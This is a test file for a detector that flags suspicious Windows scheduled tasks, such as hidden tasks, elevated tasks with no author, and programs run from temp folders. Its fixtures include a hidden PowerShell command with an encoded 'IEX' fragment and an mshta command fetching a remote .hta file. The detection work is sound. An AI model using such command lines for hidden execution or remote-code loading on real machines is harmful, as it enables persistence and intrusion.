import { describe, expect, it, vi } from "vitest";

vi.mock("../platform/powershell", () => ({ ps: vi.fn(async () => []) }));
vi.mock("../platform/elevate", () => ({ runElevated: vi.fn() }));

import { taskConcerns } from "./tasks";

const base = { command: "", hidden: false, author: "Vendor", elevated: false };

describe("taskConcerns", () => {
  it("leaves an ordinary updater alone, even in AppData", () => {
    expect(taskConcerns({ ...base, exe: '"C:\\Users\\me\\AppData\\Local\\BraveSoftware\\Update\\BraveUpdate.exe"', args: "/ua /installsource scheduler" })).toEqual([]);
  });

  it("flags a hidden, encoded PowerShell command", () => {
    const c = taskConcerns({ ...base, exe: "powershell.exe", args: "-NoP -W Hidden -enc SQBFAFgA" });
    expect(c).toContain("Runs a script host");
    expect(c).toContain("Encoded command");
    expect(c).toContain("Runs in a hidden window");
  });

  it("flags programs in temporary or public folders", () => {
    expect(taskConcerns({ ...base, exe: "C:\\Users\\me\\AppData\\Local\\Temp\\x1.exe", args: "" })).toContain("Runs from a temporary or public folder");
    expect(taskConcerns({ ...base, exe: "C:\\Users\\Public\\svc.exe", args: "" })).toContain("Runs from a temporary or public folder");
  });

  it("flags script hosts that fetch from the internet", () => {
    expect(taskConcerns({ ...base, exe: "mshta.exe", args: "https://example.test/a.hta" })).toContain("Downloads from the internet");
  });

  it("flags hidden tasks and elevated tasks without an author", () => {
    expect(taskConcerns({ ...base, exe: "C:\\Program Files\\A\\a.exe", args: "", hidden: true })).toEqual(["Hidden task"]);
    expect(taskConcerns({ ...base, exe: "C:\\Program Files\\A\\a.exe", args: "", author: null, elevated: true })).toEqual(["Runs with highest privileges, no author"]);
  });
});
